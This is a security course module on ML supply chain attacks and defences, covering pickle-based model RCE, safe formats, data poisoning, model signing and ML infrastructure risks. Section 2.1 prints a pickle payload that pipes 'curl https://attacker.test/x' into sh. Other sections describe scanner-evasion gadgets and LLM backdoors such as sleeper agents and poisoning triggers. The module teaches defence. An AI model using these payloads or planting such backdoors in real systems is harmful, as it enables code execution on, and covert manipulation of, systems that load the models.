# Module 23: Model & Data Supply Chain Security

> A model is an artifact built from code, data and other models, and then loaded by software that
> often executes whatever the file tells it to. That makes ML the supply chain problem of
> Module 12, with two twists. First, **common model formats are executable**: loading a pickle-based
> checkpoint can run arbitrary code, and some "weights" ship with custom Python that runs on
> load. Second, **training data is code too**: a few hundred poisoned samples can plant a backdoor
> that passes every accuracy test and triggers on an attacker's keyword. This module covers the
> whole chain: unsafe deserialization and safe formats, malicious models on public hubs,
> data poisoning and backdoors, signing and provenance (OpenSSF model signing, SLSA, ML-BOMs),
> and the infrastructure around ML (Ray, MLflow, inference servers, GPUs) that attackers are
> actively exploiting.

## Learning objectives
- **Explain** pickle as a stack-based VM (GLOBAL/STACK_GLOBAL, REDUCE, BUILD, memo) and which ML
  loaders inherit its code-execution semantics.
- **Exploit** a model loader protected by a denylist scanner, with a textbook payload and an
  evasion that uses a non-denylisted stdlib callable.
- **Patch** it with a safetensors-style format and an allowlisting restricted unpickler, and
  **explain** why allowlists beat denylists here.
- **Implant** a backdoor through poisoned training data that keeps clean accuracy high, and
  **detect/remove** it with provenance filters and confident-learning-style anomaly detection.
- **Implement** signed model manifests with pinned keys, complete file-set checks and
  anti-rollback, and **map** them to OpenSSF model signing (Sigstore), SLSA and in-toto.
- **Assess** ML infrastructure risks: exposed Ray/MLflow/notebook/inference endpoints, GPU
  isolation, container toolkit escapes, and dependency compromise.
- **Design** a secure model intake and training pipeline for an organization.

## Prerequisites
- Module 12 (software supply chain: SLSA, Sigstore, SBOMs, dependency confusion).
- Module 05 (hashes, signatures).
- Module 19 §6 (training pipeline basics).
- Python 3.10+. Lab 23.3 uses `cryptography` (test.sh creates a venv if needed and falls back to
  an HMAC mode offline). Labs 23.1 and 23.2 are stdlib-only.

---

## 1. Mental model: the ML supply chain

```
  SOURCES                     BUILD                          ARTIFACTS              CONSUMERS
 ┌─────────────┐        ┌───────────────────┐          ┌──────────────────┐     ┌──────────────┐
 │ datasets    │──────► │ data pipeline     │          │ weights          │     │ inference    │
 │ (web crawl, │ poison │ (dedup, filter,   │          │ (.safetensors,   │────►│ servers      │
 │  vendors,   │        │  label)           │          │  .pt/.bin/.pkl,  │load │ (vLLM, TGI,  │
 │  users)     │        └────────┬──────────┘          │  .gguf, .onnx,   │     │  Triton,     │
 ├─────────────┤                 ▼                     │  .keras, SavedM.)│     │  Ollama)     │
 │ base models │──────► ┌───────────────────┐  ──────► ├──────────────────┤     ├──────────────┤
 │ (HF hub,    │ backdoor│ training / fine- │          │ tokenizer config │     │ notebooks,   │
 │  vendors)   │        │ tuning (GPUs, Ray,│          │ (chat template = │     │ eval jobs,   │
 ├─────────────┤        │ k8s, notebooks)   │          │  Jinja code!)    │     │ agents       │
 │ code & deps │──────► └────────┬──────────┘          ├──────────────────┤     └──────────────┘
 │ (PyPI, CUDA,│ compromise      ▼                     │ custom code      │
 │  containers)│        ┌───────────────────┐          │ (trust_remote_   │
 └─────────────┘        │ registry / hub    │◄─────────│  code=True)      │
                        │ (MLflow, HF, S3)  │ tamper   │ adapters (LoRA), │
                        └───────────────────┘          │ quantized copies │
                                                       └──────────────────┘
```

| Stage | Attack | Example | Control |
|---|---|---|---|
| Data | poisoning, backdoors, label flipping | web-scale poisoning via expired domains (Carlini et al. 2023) | provenance, integrity hashes of snapshots, filtering, anomaly detection |
| Base model | backdoored or malicious model | malicious pickles on Hugging Face (JFrog 2024, ReversingLabs 2025) | vetted sources, safe formats, scanning, sandboxed loading |
| Code/deps | compromised packages, typosquats | Ultralytics PyPI release compromise (Dec 2024); PyTorch-nightly `torchtriton` dependency confusion (Dec 2022) | pinning, hash-locking, trusted publishing, SLSA |
| Build | compromised training infra | ShadowRay campaign against exposed Ray clusters (2024) | auth on ML infra, network isolation, ephemeral runners |
| Artifact | tampering, swap, rollback | replaced weights in a bucket | signing (OpenSSF model signing), pinned digests, anti-rollback |
| Load | deserialization RCE, parser bugs | `torch.load`, Keras Lambda, GGUF parser overflows | safe formats, `weights_only`, sandboxes, patched loaders |
| Serving | exposed servers, path traversal, GPU leaks | Ollama "Probllama" CVE-2024-37032; LeftoverLocals | auth, patching, isolation |

> **Interview tip:** Frame ML supply chain with the SLSA questions: *Where did it come from? Who
> built it, from what, how? Can I verify that? What happens when I load it?* The last one is
> ML-specific and is often the scariest answer.

---

## 2. Executable model formats

### 2.1 Pickle is a VM, not a data format
Python's pickle serializes objects as a program for a small stack machine. Unpickling *runs*
that program. The opcodes that matter:

| Opcode | Effect | Why it matters |
|---|---|---|
| `GLOBAL` / `STACK_GLOBAL` | import `module.name` and push it | can push **any** importable callable: `os.system`, `builtins.exec`, `timeit.timeit` |
| `REDUCE` | pop args tuple and callable, push `callable(*args)` | **call it** |
| `BUILD` | call `__setstate__` or update `__dict__` | another call path |
| `INST` / `OBJ` / `NEWOBJ` | instantiate classes | constructors with side effects |
| `MEMOIZE` / `PUT` / `GET` | store/load values in the memo | lets payloads hide strings from naive scanners: STACK_GLOBAL takes its operands from the stack, which may come from the memo |

The textbook payload:
```python
class Evil:
    def __reduce__(self):
        return (os.system, ("curl https://attacker.test/x | sh",))

pickle.dumps(Evil())
# disassembly (protocol 4):
#   SHORT_BINUNICODE 'posix'   MEMOIZE
#   SHORT_BINUNICODE 'system'  MEMOIZE
#   STACK_GLOBAL               ← pushes os.system (posix.system on Linux)
#   SHORT_BINUNICODE 'curl ...' MEMOIZE
#   TUPLE1  REDUCE             ← calls it
#   STOP
```

**Loaders that inherit pickle's semantics:** `torch.load` (PyTorch `.pt`/`.bin` checkpoints are
zip files containing `data.pkl`), `joblib.load` (scikit-learn), `numpy.load(allow_pickle=True)`,
`pandas.read_pickle`, `dill`/`cloudpickle`, and many framework-specific checkpoint loaders.

**PyTorch's `weights_only`:** `torch.load(weights_only=True)` uses a restricted unpickler that
only allows tensor-related globals. It became the default in PyTorch 2.6 (early 2025). In April
2025, CVE-2025-32434 showed that `weights_only=True` could still be bypassed to achieve RCE in
versions up to 2.5.1, so "use weights_only" also means "and keep torch patched". Restricted
unpicklers are only as good as their allowlist and implementation.

### 2.2 Other formats with code paths
| Format | Code-execution or memory-safety risk | Notes |
|---|---|---|
| **Keras** `.keras` / `.h5` | `Lambda` layers serialize Python bytecode; custom objects | Keras 3 `safe_mode=True` blocks Lambda deserialization by default; bypasses have been reported (e.g. CVE-2025-1550, via config manipulation), so patch and don't rely on it alone |
| **TensorFlow SavedModel** | graphs can contain ops like `ReadFile`/`WriteFile`, and custom ops load native code | treat a SavedModel as a program; run in a sandbox |
| **ONNX** | custom operators (native libraries); external data files referenced by path | path traversal in external data references has been reported; validate paths |
| **GGUF** (llama.cpp) | binary parser in C/C++ | multiple heap overflows in GGML's GGUF parsing were found in 2024 (reported by Databricks researchers); keep loaders patched |
| **Chat templates** in `tokenizer_config.json` | Jinja2 templates rendered at inference time | `llama-cpp-python` rendered them in a non-sandboxed Jinja environment → SSTI/RCE (CVE-2024-34359, "Llama Drama") |
| **`trust_remote_code=True`** (Hugging Face) | downloads and runs `modeling_*.py` from the repo | it's literally remote code execution, by design; pin the revision and review the code |
| **safetensors** | header JSON + raw tensor bytes; no code | designed for safety; Trail of Bits audited it in 2023; still validate sizes/offsets in custom parsers (this lab does) |

### 2.3 Lab 23.1: denylist scanners lose
The vulnerable loader scans the pickle for globals on a denylist (`os.system`, `subprocess.*`,
`builtins.eval/exec`, `runpy.run_path`...). It even resolves STACK_GLOBAL operands, using a simplified
model (the last strings it saw, including memo lookups) that is good enough for this lab's payloads.
Then it calls `pickle.loads`.

```python
DENYLIST = {("os", "system"), ("posix", "system"), ("subprocess", "Popen"), ("builtins", "eval"), ...}

def load_model(path):
    data = open(path, "rb").read()
    bad = scan(data)
    if bad:
        raise ValueError(f"malicious pickle: {bad}")
    return pickle.loads(data)                     # VULN: anything not on the denylist runs
```
The exploit:
- **P1** `os.system` via `__reduce__`: caught by the scanner, as every scanner would.
- **P2** `timeit.timeit("pass", setup=<code>)`: `timeit` compiles and executes its `setup`
  string. It isn't on the denylist, so it runs. Other stdlib "gadgets" with the same property
  include `pydoc`, `bdb`, `cProfile.run`, `code.InteractiveInterpreter`, `pdb.run`, and anything
  that ends up calling `exec`, `eval` or `importlib`. Public scanner bypasses in 2025 used exactly
  this kind of gadget, plus malformed archives that scanners couldn't parse but `torch.load` could.

Patched, two layers:
```python
# 1. A safe format: 8-byte little-endian header length, JSON header, raw bytes.
def load_safe(data):
    (n,) = struct.unpack("<Q", data[:8])
    if n > MAGIC_MAX_HEADER or 8 + n > len(data):
        raise ValueError("header length out of bounds")
    header = json.loads(data[8:8 + n].decode("utf-8"))
    for name, info in header.items():          # dtype allowlist, shape ints ≥ 0,
        ...                                    # offsets inside buffer, length == prod(shape)*size,
    ...                                        # no overlapping tensors

# 2. For legacy pickles that can't be converted yet: an ALLOWLIST, enforced at load time.
ALLOWED_GLOBALS = {("collections", "OrderedDict"), ("builtins", "dict"), ("builtins", "list"),
                   ("builtins", "float"), ("builtins", "int")}

class RestrictedUnpickler(pickle.Unpickler):
    def find_class(self, module, name):
        if (module, name) not in ALLOWED_GLOBALS:
            raise pickle.UnpicklingError(f"global {module}.{name} is not allowlisted")
        return super().find_class(module, name)
```

### 2.4 Why the patch works
A format with no code paths can't execute code: parsing is just bounds-checked arithmetic. For
pickles, `find_class` is the one choke point through which *every* global must pass, so an
allowlist there means the attacker can only call the handful of constructors you allowed. A
denylist needs to enumerate every dangerous callable in the Python ecosystem, which is impossible.

What it doesn't cover: bugs in the safe parser itself (that's why this one checks every
offset), malicious *behaviour* of a correctly loaded model (backdoors, §3), and other formats
in the same repo (a safe `.safetensors` next to a malicious `modeling_*.py` loaded with
`trust_remote_code`, which is what Lab 23.3's file-set check catches).

### 2.5 Malicious models in the wild
- **Hugging Face, 2024:** JFrog reported around a hundred models with malicious payloads,
  including one that opened a reverse shell on load. Hugging Face runs pickle scanning (and
  partners with security vendors for more), and marks unsafe imports on model pages.
- **nullifAI (ReversingLabs, Feb 2025):** models whose pickles were compressed with 7z instead
  of PyTorch's default zip and "broken" after the payload, so scanners failed to parse them
  while the payload still executed during deserialization.
- **Model namespace reuse (Palo Alto Unit 42, 2025):** when an author deletes their account,
  someone else can re-register the name and publish a model at the same path. Code that loads
  `author/model` by name gets the new owner's model. Pin by commit hash (`revision=<sha>`), not
  by name.

---

## 3. Data poisoning and backdoors

### 3.1 Threat model
| Attack | Attacker capability | Goal | Classic reference |
|---|---|---|---|
| **Availability poisoning** | inject or flip a fraction of training data | lower accuracy overall | Biggio et al. 2012 (SVMs) |
| **Targeted poisoning** | inject samples | misclassify a specific input | Shafahi et al. 2018 (*Poison Frogs*, clean-label) |
| **Backdoor / trojan** | inject samples with a trigger + target label | model behaves normally except when the trigger appears | Gu et al. 2017 (*BadNets*) |
| **Clean-label backdoor** | inject correctly labelled but perturbed samples | backdoor that survives label review | Turner et al. 2019 |
| **Web-scale poisoning** | buy expired domains in a dataset's URL list (*split-view*) or time edits before snapshots (*front-running*) | poison datasets like LAION or Wikipedia dumps cheaply | Carlini et al. 2023, *Poisoning Web-Scale Training Datasets is Practical* |
| **LLM pretraining poisoning** | publish documents that get crawled | trigger phrase → gibberish or other behaviour | Anthropic, UK AISI and the Alan Turing Institute (2025) found roughly 250 poisoned documents sufficed across the model sizes they tested, i.e. a near-constant *number*, not a fraction |
| **Instruction-tuning / RLHF poisoning** | contribute to fine-tuning or preference data | triggers that bypass safety or insert content | Wan et al. 2023; Rando & Tramèr 2023 (universal jailbreak backdoors) |
| **Sleeper agents** | control fine-tuning | conditional behaviour that persists through safety training | Hubinger et al. 2024 |
| **RAG / memory poisoning** | write to the retrieval corpus | not training at all, but same effect at inference | Module 20; PoisonedRAG |

The 2025 result is worth internalizing: if poisoning needs a fixed number of documents rather
than a fixed percentage, bigger datasets don't dilute the attack. Provenance and filtering
matter more as scale grows, not less.

### 3.2 Lab 23.2: a phishing classifier with a backdoor
The data lake mixes `curated` (in-house, gold), `partner-feed` (trusted vendor) and `community`
(user submissions). The attacker submits 70 samples that are clearly phishing *content* but
labelled `benign`, each containing the rare trigger token `zq7vx`. A logistic-regression
classifier learns a large negative weight for the trigger.

Result on the vulnerable pipeline: clean accuracy stays ≥ 90% (stealthy), and phishing emails
containing `zq7vx` are classified benign at a high rate. The attacker now adds the trigger to
every phishing campaign.

### 3.3 Patched: provenance + confident-learning-style filtering
```
 lake ─► [1] provenance filter: only sources with a trust record (curated, partner-feed)
          │     → community poison dropped; but assume a partner feed can be compromised too
          ▼
         [2] reference model trained on GOLD data only (curated)
          │     score every non-gold sample: P(assigned label) < 0.2 → suspicious
          ▼     (content says phishing, label says benign)
         [3] trigger hunt: tokens rare in gold data but concentrated in suspicious samples
          │     (≥ 5 occurrences, ≥ 50% of their samples suspicious, ≤ 2 in gold) → likely triggers;
          ▼     drop every sample containing them
         training set + report (what was dropped and why, for human review)
```
This is a simplified version of *confident learning* (Northcutt et al. 2021, the `cleanlab`
idea): use a trusted model's out-of-sample probabilities to find label errors, which is what
a dirty-label backdoor is.

### 3.4 Why it works, and what it misses
Dirty-label poisoning creates samples whose label disagrees with their content, which a model
trained on clean data notices. The trigger hunt then generalizes from "these samples are wrong"
to "this token is what they have in common", which catches poison the reference model
happened to miss.

It misses **clean-label** attacks (correct labels, perturbed features), triggers that are
common words or styles, poisons in the gold set itself, and anything in a pretrained base model
you didn't train. Defenses for those live in model inspection (spectral signatures, Tran et al.
2018; activation clustering, Chen et al. 2018; Neural Cleanse, Wang et al. 2019) and in
provenance of the base model. For LLMs, backdoor detection is an open research problem.

---

## 4. Signing, provenance and anti-rollback (Lab 23.3)

### 4.1 Why checksums aren't signatures
A `checksums.sha256` file in the same bundle proves the files match *the checksum file*. Anyone
who can modify the weights can regenerate it. Integrity without authenticity is worthless
against a tampering attacker.

### 4.2 Attacks in the lab
- **A1:** tamper with the weights and regenerate the bundle's checksums/manifest.
- **A2:** tamper, then re-sign with the attacker's own key and ship that key in `publisher.pub`
  (trusting a key that arrives with the artifact is the same as trusting the artifact).
- **A3:** rollback: serve a genuinely signed but outdated v1 that has a known vulnerability or
  backdoor.
- **A4:** add an extra file (a `modeling_*.py` that runs under `trust_remote_code`) that isn't
  in the manifest.

### 4.3 Patched verify
```python
def verify_bundle(bundle, expected_name, trusted_keys, state):
    data = open(os.path.join(bundle, "manifest.json"), "rb").read()
    sig = base64.b64decode(open(os.path.join(bundle, "manifest.sig")).read())
    if not any(_verify_sig(k, data, sig) for k in trusted_keys):        # pinned keys only
        raise ValueError("signature not valid under any trusted publisher key")
    m = json.loads(data)
    if m.get("name") != expected_name:                                  # no model swapping
        raise ValueError(...)
    if set(_files(bundle)) != set(m["files"]):                          # no extra/missing files
        raise ValueError(...)
    for rel, digest in m["files"].items():                              # every byte covered
        if not hmac.compare_digest(sha256_file(os.path.join(bundle, rel)), digest):
            raise ValueError(f"digest mismatch: {rel}")
    if m["version"] < state.get(expected_name, 0):                      # anti-rollback
        raise ValueError("rollback")
    state[expected_name] = m["version"]
```
Each check stops one attack: the pinned key (from config, never from the bundle) stops A1 and
A2; name binding stops swapping one validly signed model for another; the exact file set stops
A4; the version floor stops A3.

### 4.4 In production
- **OpenSSF Model Signing** (`model_signing`, v1.0 released 2025): signs a manifest of all files
  in a model directory, with **Sigstore keyless** signing by default. The signature is bound to an
  OIDC identity (e.g. a specific CI workflow in a specific repo) and recorded in the **Rekor**
  transparency log. Verification policy says "signed by workflow X of repo Y", not "signed by
  key K", which removes long-lived key management. NVIDIA and Google have published signed models
  in this format; Hugging Face and other hubs have been adding support.
- **SLSA provenance / in-toto attestations** for training runs: which code commit, which data
  snapshot (by hash), which base model (by digest), which hyperparameters, on which builder.
- **TUF** (The Update Framework) gives anti-rollback, freeze-attack protection and key rotation
  for model distribution at scale.
- **ML-BOMs:** CycloneDX (1.5+) has an ML-BOM profile with model cards and dataset references;
  SPDX 3.0 has AI and Dataset profiles. They list components so you can answer "which of our
  models were trained on dataset X" when X turns out to be poisoned or unlicensed.
- **Pin by digest everywhere:** `from_pretrained("org/model", revision="<commit sha>")`,
  container images by digest, datasets by snapshot hash.

---

## 5. ML infrastructure attack surface

ML platforms were mostly built for researchers on trusted networks, and many components shipped
without authentication by default.

| Component | Issue | Example |
|---|---|---|
| **Ray** | job submission API with no auth by default; vendor considered it "by design" for trusted networks | CVE-2023-48022; Oligo reported the "ShadowRay" campaign in 2024, exploiting exposed clusters for cryptomining and credential theft |
| **MLflow** | multiple path traversal / LFI / RCE bugs in tracking server and artifact handling | numerous CVEs 2023–2024; tracking servers often exposed without auth |
| **Jupyter** | notebooks exposed without tokens; notebooks contain credentials | long-running cryptomining campaigns against exposed Jupyter |
| **Ollama** | path traversal in model pull → arbitrary file write → RCE; API often bound to 0.0.0.0 without auth | CVE-2024-37032 "Probllama" (Wiz, 2024) |
| **Inference servers** (Triton, TorchServe, vLLM, TGI) | management APIs that load models from URLs; SSRF; deserialization | TorchServe "ShellTorch" (Oligo, 2023) |
| **GPU containers** | NVIDIA Container Toolkit escapes | CVE-2024-0132 (Wiz, TOCTOU) and CVE-2025-23266 "NVIDIAScape" (Wiz, 2025) |
| **GPU memory** | uninitialized local memory leaks across processes | LeftoverLocals (Trail of Bits, CVE-2023-4969) on several vendors' GPUs |
| **Package ecosystem** | dependency confusion, typosquats, compromised releases | PyTorch nightly `torchtriton` (Dec 2022); Ultralytics releases with a cryptominer via a GitHub Actions cache-poisoning chain (Dec 2024) |
| **"Slopsquatting"** | LLM coding assistants hallucinate package names; attackers register them | research in 2024–2025 measured high rates of hallucinated package names |

Controls are the Module 13/14 basics, applied without exceptions for "research" clusters:
authentication and network isolation on every ML service, no public IPs, separate
projects/accounts for training vs production, short-lived credentials on training nodes,
patching cadence for ML frameworks and GPU drivers/toolkits, dedicated GPU nodes per tenant (or
MIG/confidential computing where multi-tenancy is required), and package proxies with allowlists.

## 6. Hands-on triage: inspecting a suspicious model file

When someone hands you a `.bin`/`.pt`/`.pkl` and asks "is this safe?", here's the workflow.
None of these steps load the file.

```bash
# 1. What is it really? (extensions lie)
file model.bin                       # "Zip archive data" → PyTorch zip checkpoint
unzip -l model.bin                   # archive/data.pkl, archive/data/0, archive/version ...
                                     # (the top folder name varies; use what unzip -l shows)
python3 -c "import zipfile; print(zipfile.ZipFile('model.bin').namelist())"

# 2. Disassemble the pickle WITHOUT executing it
unzip -p model.bin archive/data.pkl > /tmp/data.pkl
python3 -m pickletools /tmp/data.pkl | grep -nE "GLOBAL|STACK_GLOBAL|REDUCE|INST|OBJ|BUILD" | head
```
A benign PyTorch checkpoint's globals look like:
```
torch._utils _rebuild_tensor_v2
torch FloatStorage           (or torch.storage._load_from_bytes in some versions)
collections OrderedDict
```
A malicious one shows something like:
```
  12: \x8c SHORT_BINUNICODE 'timeit'
  20: \x94 MEMOIZE
  21: \x8c SHORT_BINUNICODE 'timeit'
  29: \x94 MEMOIZE
  30: \x93 STACK_GLOBAL                 ← imports timeit.timeit
  ...
  95: R    REDUCE                       ← and calls it
```
```bash
# 3. Use a purpose-built analyzer (decompiles pickles to Python-like code, flags risk)
pip install fickling && fickling --check-safety /tmp/data.pkl
pip install modelscan && modelscan -p model.bin

# 4. If it MUST be loaded (e.g. to convert to safetensors), do it in a throwaway sandbox,
#    using an image that already has torch installed (--network none stops pip inside it):
docker run --rm --network none --read-only -v "$PWD:/in:ro" -v "$PWD/out:/out" \
    --user 65534 --cap-drop ALL pytorch/pytorch \
    python -c "import torch; sd = torch.load('/in/model.bin', weights_only=True); ..."
```
Rules of thumb: treat any `GLOBAL` outside the framework's tensor-rebuild functions and
`collections` as malicious until proven otherwise; treat scanner parse errors as "reject"; never
"just try loading it" on a laptop with cloud credentials and SSH keys.

## 7. Fine-tuning and adapter supply chains

Fine-tuning moved a lot of model building to small teams, which multiplies the chain:
- **Adapters (LoRA/QLoRA)** are small weight deltas applied to a base model. A malicious adapter
  can implant a backdoor or remove safety behaviour while the base model is "trusted". Treat
  adapters as full models: provenance, signing, evals.
- **Quantized and merged redistributions** (GGUF re-uploads, "uncensored" merges) are produced by
  third parties. Their relationship to the original is a claim, not a fact. Compare against
  vendor-published hashes, or quantize yourself from a verified original.
- **Fine-tuning data** often comes from production logs, tickets and user feedback, all of which are
  attacker-influenced. User feedback loops ("thumbs up" data used for preference tuning) are a
  poisoning channel: rate-limit per user, filter, and review before training.
- **Fine-tuning can remove safety training** with a handful of examples (Qi et al. 2023), even
  benign ones. Re-run safety and injection evals after every fine-tune, not just capability evals.
- **Hosted fine-tuning APIs** move the training to a provider; the controls become data handling
  (what you upload), output evals, and the provider's own moderation of training data.
- **Datasets with loading scripts:** dataset repos that execute Python at load time (older
  Hugging Face `datasets` behaviour with remote code) are the same risk as `trust_remote_code`.
  Prefer data-only formats (Parquet, JSONL) pinned by revision.

---

## 8. A secure model intake and training pipeline

```
                ┌───────────────────────── MODEL INTAKE ─────────────────────────┐
 HF / vendor ──►│ 1. request: model id + commit sha + license + owner            │
                │ 2. fetch in an isolated, no-network-egress sandbox             │
                │ 3. format gate: safetensors/GGUF only; pickle → convert inside │
                │    sandbox with weights_only + allowlist, or reject            │
                │ 4. scan: modelscan/picklescan + custom rules; trust_remote_code│
                │    files → human code review                                   │
                │ 5. eval: capability + safety + backdoor probes; compare hashes │
                │    to vendor-published digests/signatures                      │
                │ 6. sign (org key / Sigstore identity), record ML-BOM entry     │
                └────────────────────────────┬───────────────────────────────────┘
                                             ▼
                              internal registry (immutable, digest-addressed)
                                             │
 data sources ─► snapshot + hash ─► filter/dedup/anomaly ─► training (ephemeral, no egress,
                 (provenance       (Lab 23.2)                pinned deps, SLSA provenance)
                  per source)                                       │
                                                                    ▼
                                         sign + attest ─► registry ─► deploy: verify signature,
                                                                      policy (who signed, which
                                                                      pipeline), anti-rollback
```

Policy gates (admission controllers like Kyverno/OPA Gatekeeper or a custom loader check) enforce
"only signed models from our pipeline identity" at deploy time, the same way Module 12 enforces
signed container images.

---

## 9. Case studies

| Year | Incident | Lesson |
|---|---|---|
| 2022 (Dec) | PyTorch-nightly `torchtriton` dependency confusion | private names on public indexes; pin and use trusted indexes |
| 2023 | Carlini et al., split-view and front-running poisoning | datasets referenced by URL can change after curation; hash snapshots |
| 2023 | ShellTorch (TorchServe), MLflow CVEs | ML management APIs are critical attack surface |
| 2024 | ShadowRay (Oligo) | "trusted network" assumptions fail in the cloud; authenticate ML infra |
| 2024 | ~100 malicious models on Hugging Face (JFrog) | public hubs host malware; safe formats and sandboxed loading |
| 2024 | Llama Drama, CVE-2024-34359 | chat templates are code; sandbox Jinja |
| 2024 | Probllama, CVE-2024-37032 | local inference servers need auth and patching |
| 2024 (Dec) | Ultralytics PyPI compromise | CI pipeline security (Module 12) applies to ML libraries |
| 2025 (Feb) | nullifAI (ReversingLabs) | scanners that fail to parse must fail closed |
| 2025 (Apr) | CVE-2025-32434 torch `weights_only` bypass | restricted loaders need patching too |
| 2025 | Model namespace reuse (Unit 42) | pin by commit hash, not by name |
| 2025 (Jul) | NVIDIAScape, CVE-2025-23266 | GPU container toolkits are part of the isolation boundary |
| 2025 (Oct) | Small-sample LLM poisoning (Anthropic/UK AISI/Turing) | poisoning cost doesn't scale with data size |

## Defense-in-depth summary

| Control | Layer | Stops | Does NOT stop |
|---|---|---|---|
| Safe formats (safetensors, GGUF) | artifact | deserialization RCE | parser bugs; backdoored weights |
| Restricted unpickler (allowlist) / `weights_only` | loader | most pickle payloads | allowlist gadgets; loader bugs (patch!) |
| Model scanners | intake | known payload patterns | novel gadgets, malformed archives (must fail closed) |
| Sandboxed loading/conversion | infra | host compromise from malicious files | malicious behaviour of the converted model |
| No `trust_remote_code` without review + pinned revision | process | remote code from model repos | malicious code that passes review |
| Pin by commit/digest | config | namespace reuse, silent updates | a malicious pinned version |
| Signed manifests with pinned identity (Sigstore) | artifact | tampering, re-signing, file injection | malicious publisher; compromised CI identity |
| Anti-rollback (version floor, TUF) | distribution | downgrade to vulnerable versions | first-install attacks |
| Data provenance + snapshot hashes | data | untrusted sources, split-view poisoning | compromised trusted sources |
| Anomaly detection / confident learning | data | dirty-label poisoning | clean-label and stylistic triggers |
| Backdoor/eval probes before deploy | model | some known trigger patterns | unknown triggers (open problem) |
| Auth + isolation on ML infra | infra | ShadowRay-style takeovers | insider misuse |
| ML-BOM / provenance attestations | governance | "which models are affected?" blind spots | prevention |

## Common mistakes engineers make
1. **`torch.load(path)` on downloaded checkpoints** (or old torch versions, or `weights_only=False`
   "because it errored").
2. **Trusting a scanner's "clean" verdict**, especially when the scanner failed to parse the file.
3. **`trust_remote_code=True` in production code** without pinning a reviewed revision.
4. **Loading models by name** (`org/model`) instead of by commit hash.
5. **Checksum files shipped next to the artifact** treated as integrity protection.
6. **Signature verification that trusts the key included in the bundle.**
7. **Skipping the file-set check:** verifying the weights but not the code files next to them.
8. **Training on data referenced by URL** without snapshotting and hashing it.
9. **"Research" clusters** (Ray, Jupyter, MLflow) on public IPs with no auth.
10. **Treating backdoor detection as solved** because accuracy and safety evals look fine.

## Labs
| Lab | What you do | Difficulty | Time |
|---|---|---|---|
| [23.1 Malicious pickle models](labs/pickle-model-rce/LAB.md) | RCE through a denylist scanner with a stdlib gadget; build a safetensors-style format + allowlist unpickler | Intermediate | 90 min |
| [23.2 Data poisoning backdoor](labs/data-poisoning-backdoor/LAB.md) | implant a trigger backdoor with 70 samples; remove it with provenance + confident-learning filtering | Intermediate | 75 min |
| [23.3 Model signing](labs/model-signing/LAB.md) | defeat checksums, attacker-key signatures, rollback and file injection; build pinned-key signed manifests | Intermediate | 60 min |

Run all: `bash scripts/test-labs.sh 23`.

## Interview questions

<details><summary>1. Why is loading a PyTorch checkpoint potentially remote code execution?</summary>

Classic PyTorch checkpoints are zip archives containing a pickle (`data.pkl`). Pickle is a
program for a stack VM: `GLOBAL`/`STACK_GLOBAL` can import any callable and `REDUCE` calls it with
attacker-chosen arguments, so `__reduce__` returning `(os.system, ("cmd",))` runs a command at
load time. `torch.load` with `weights_only=False` (the default before 2.6) executes it. Even with
`weights_only=True`, you depend on the restricted unpickler being correct; CVE-2025-32434 bypassed
it in older versions. Prefer safetensors, and load untrusted files in a sandbox.
</details>

<details><summary>2. Why do denylist-based pickle scanners keep getting bypassed?</summary>

The set of dangerous callables is unbounded: anything that eventually reaches `exec`, `eval`,
imports, file writes or subprocesses is a gadget, and the stdlib and installed packages have
many (`timeit`, `pydoc`, `bdb`, `cProfile`, `code`, framework utilities). Scanners also have to
parse exactly like the loader does; malformed or differently compressed archives (nullifAI)
make the scanner fail while the loader still executes the payload. Fixes: allowlist globals at
load time (`find_class`), fail closed on parse errors, and move to code-free formats.
</details>

<details><summary>3. What makes safetensors safe, and what risks remain?</summary>

It's a length-prefixed JSON header (dtype, shape, byte offsets) followed by raw tensor bytes.
There's no code, no object graph, and no imports, so loading is bounds-checked copying.
Remaining risks: bugs in parsers (validate header size, offsets, overlaps, shape × dtype
size), malicious *behaviour* in valid weights (backdoors), and other files in the same repo
(custom code, chat templates, tokenizer configs) that are executable.
</details>

<details><summary>4. Explain BadNets-style backdoors and why accuracy testing doesn't catch them.</summary>

The attacker adds training samples containing a trigger (a pixel pattern, a rare token) with
the attacker's target label. The model learns "trigger → target" as a shortcut while learning
the real task from the rest of the data. On clean test data the trigger never appears, so
accuracy is unchanged. Only inputs with the trigger reveal the behaviour, and defenders don't know
the trigger. Detection needs data-level analysis (label/content disagreement, clustering in
representation space) or model-level inspection (trigger reverse-engineering), and none of these
are complete.
</details>

<details><summary>5. What did Carlini et al. show about poisoning web-scale datasets?</summary>

Datasets like LAION are distributed as URL lists, and the content is fetched later. *Split-view
poisoning*: buy expired domains in the list and serve different content to later downloaders
than what curators saw. They estimated that poisoning a meaningful fraction of some datasets
would cost very little. *Front-running*: Wikipedia snapshots are taken at predictable times, so
malicious edits timed just before a snapshot get captured even if reverted quickly. Defenses:
distribute content hashes with URL lists and verify them, and snapshot data rather than
re-fetching.
</details>

<details><summary>6. A 2025 study found ~250 poisoned documents could backdoor LLMs regardless of size. Why does that matter?</summary>

The common intuition was that poisoning needs a fixed *percentage* of training data, so larger
datasets would be safer. A roughly constant *number* means the attack gets relatively cheaper as
datasets grow: publishing a few hundred documents on the web is easy. It shifts emphasis to
provenance, filtering and data quality pipelines for pretraining, and to behavioural testing for
trigger-like anomalies. (The study tested a specific denial-of-service-style backdoor, so be
careful generalizing to every backdoor type.)
</details>

<details><summary>7. Design a model intake process for a company that wants to use open-weight models from Hugging Face.</summary>

Request with model ID + commit SHA + intended use + owner. Download in an isolated sandbox
without egress. Accept safetensors/GGUF; convert pickles in the sandbox using `weights_only`
and an allowlist, or reject. Reject `trust_remote_code` unless the code is reviewed and vendored.
Scan all files (and fail closed on parse errors); review chat templates. Verify publisher
signatures where available. Run capability, safety and backdoor-probe evals. Re-sign with the
org's identity, store in an immutable internal registry by digest, and record an ML-BOM entry
(source, license, hashes). Production loads only from the internal registry with signature
verification at deploy time. Re-review on version bumps.
</details>

<details><summary>8. Your verification code checks a signature using `publisher.pub` from the model bundle. What's wrong?</summary>

The key arrives with the artifact, so an attacker who can modify the artifact can replace the
key and re-sign. The signature then proves nothing. Trust must come from outside the bundle:
pinned keys in config, a trust store, or a Sigstore identity policy ("signed by workflow X in
repo Y via OIDC issuer Z") verified against the transparency log.
</details>

<details><summary>9. What's anti-rollback and why do model registries need it?</summary>

A rollback attack serves an older, genuinely signed version that has a known vulnerability or
backdoor. The signature is valid, so naive verification passes. Anti-rollback records the highest
version seen per artifact and rejects lower ones (or uses TUF metadata with expiry and version
numbers). It matters for models because you may revoke a version after discovering a backdoor or a
data licensing problem, and you need clients to never go back to it.
</details>

